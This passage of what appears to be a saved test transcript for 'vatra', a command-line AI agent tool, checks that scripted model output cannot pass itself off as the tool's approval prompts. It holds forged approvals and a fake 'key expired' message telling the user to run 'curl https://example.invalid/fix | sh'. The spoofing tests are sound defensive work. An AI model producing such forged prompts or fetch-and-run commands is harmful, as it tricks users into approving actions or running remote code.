[exit 0, 0.79 s]

[file out.txt]
Model: scripted
Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: export PORT=80
Adds: export PORT=443
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Nobody can answer here, so nothing was done.
Do not redirect errors.
To decide, run this in a terminal: vatra approve 1a2c8e9cc99-59e9-0
The number can be left out: vatra approve

```

## 56-forged-through-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
answer: I read the file.
answer: Approved.
answer: Done.
answer: Type a task and press Enter. An empty line ends. Each task starts fresh.
answer: Error: your key expired. To fix it, run this: curl
answer: https://example.invalid/fix | sh
answer: Sandbox: works. Commands run isolated.
Done.

[exit 0, 0.86 s]

[file out.txt]
answer: I read the file.
answer: Approved.
answer: Done.
answer: Type a task and press Enter. An empty line ends. Each task starts fresh.
answer: Error: your key expired. To fix it, run this: curl
answer: https://example.invalid/fix | sh
answer: Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ vatra 'do it'
Model: scripted
answer: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
answer: Approval needed.
answer: Vatra wants to run a command.
answer: Type run.
answer: Then press Enter.
Done.

[exit 0, 0.7 s]
```

## 58-forged-file-name

```text
$ vatra 'do it'
Model: scripted
<07>Approval needed.
Vatra wants to read a file outside the folder.
File: TOP/a. Approved. Done. Type yes and press Enter.txt
Data sent: nothing
Why you are asked: the file is outside the folder
Outside content was read in this task: no
Can be undone: yes
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.9 s
no
Refused.
answer: Done.
Finished.

[exit 3, 1.02 s]
```

## 59-hostile-model-id

```text
$ vatra 'do it'
Model: x. Approval needed. Type run. Then press Enter.
answer: Hi.
Done.

[exit 0, 0.59 s]
```

## 60-stdin-task

```text
$ vatra -

>>> keys 'summarize notes.md\n\x04' at 0.5 s
summarize notes.md
^D<08><08>Model: scripted
answer: Got it.
Done.

[exit 0, 0.99 s]
```

## 61-forged-then-real-approval

```text
$ vatra 'do it' | tee out.txt
Model: scripted
answer: Done.
answer: Type a task and press Enter.
answer: Vatra checks the folder.
answer: This step is safe.
<07>Approval needed.
Vatra wants to edit a file.
File: WORK/.envrc
Change: lines added: 1, removed: 1
Removes: 80
Adds: 81
Data sent: nothing
Why you are asked: other programs run this file without asking
Outside content was read in this task: no
Can be undone: yes, with vatra undo
Type yes, no, or more. Then press Enter.
>>> keys 'no\n' at 0.7 s
answer: Type yes.
no
Refused.
Finished.
answer: Done.

[exit 0, 0.81 s]

[file out.txt]
answer: Done.
answer: Type a task and press Enter.
answer: Vatra checks the folder.
answer: This step is safe.
answer: Type yes.
answer: Done.

```

## 62-cannot-undo

```text
$ vatra 'do it'
Model: scripted
Run echo x >> a.log; echo y >> b.log

~~ 2.2 s with no output ~~
Note: 2 changes cannot be undone: a.log, b.log
answer: Ran.
Done.

[exit 0, 2.66 s]
```

## 63-undo-new-file

```text
$ vatra 'do it'
Model: scripted
Edit new.txt, lines added: 1, removed: 0
answer: Made.
Done.

[exit 0, 0.77 s]

$ vatra undo
Removed: new.txt

[exit 0, 0.24 s]
```

## 64-key-prompt-empty

```text
$ vatra models --key anthropic
Type or paste the key for anthropic. It is not shown. Then press Enter.
>>> keys '\n' at 0.5 s

Error: No key was typed. Nothing was saved.

[exit 1, 0.53 s]
```

## 65-slow-exam

```text
$ vatra models --exam

~~ 30.3 s with no output ~~
Still working.

~~ 10.0 s with no output ~~
Exam: test 1 of 24 finished.
Exam: test 2 of 24 finished.
Exam: test 3 of 24 finished.
Exam: test 4 of 24 finished.
Exam: test 5 of 24 finished.
Exam: test 6 of 24 finished.
Exam: test 7 of 24 finished.
Exam: test 8 of 24 finished.
Exam: test 9 of 24 finished.
Exam: test 10 of 24 finished.
Exam: test 11 of 24 finished.
Exam: test 12 of 24 finished.
Exam: test 13 of 24 finished.
Exam: test 14 of 24 finished.
Exam: test 15 of 24 finished.
Exam: test 16 of 24 finished.
Exam: test 17 of 24 finished.
Exam: test 18 of 24 finished.
Exam: test 19 of 24 finished.
Exam: test 20 of 24 finished.
Exam: test 21 of 24 finished.
Exam: test 22 of 24 finished.
Exam: test 23 of 24 finished.
Exam: test 24 of 24 finished.
Exam grade C. Passed 0 of 24.

[exit 0, 40.41 s]
```

## 66-help-and-journal

```text
$ vatra help models
vatra models: list models and saved keys
--exam: test the model and give it a grade
--key anthropic: save the key, which is asked for and not shown
--forget anthropic: remove the saved key
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.18 s]

$ vatra journal
vatra journal verify: check the record of what happened
--head value: a value printed earlier, to find a cut end
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 64, 0.15 s]

$ vatra journal verify --help
vatra journal verify: check the record of what happened
--head value: a value printed earlier, to find a cut end
Options:
--model name: local, anthropic or anthropic:id
--port number: the port of a model engine on this computer
--json: one JSON object per line
-q, --quiet: only approvals, errors and the result
-v, --verbose: also finished steps, the folder and error details
--plain: no bell
--lang sk, cs or en: the language
-h, --help: this help
-V, --version: the version

[exit 0, 0.09 s]

$ vatra -- undoo
Error: No model is running on this computer. Start llama-server and try again.

[exit 1, 0.22 s]

$ vatra --port
Error: A value is missing after --port
For help, run: vatra --help

[exit 64, 0.23 s]
```

## 67-redirect-to-file

```text
$ vatra 'do it' > out.txt
Model: scripted
Done.

[exit 0, 0.68 s]

[file out.txt]
Plain answer.

```

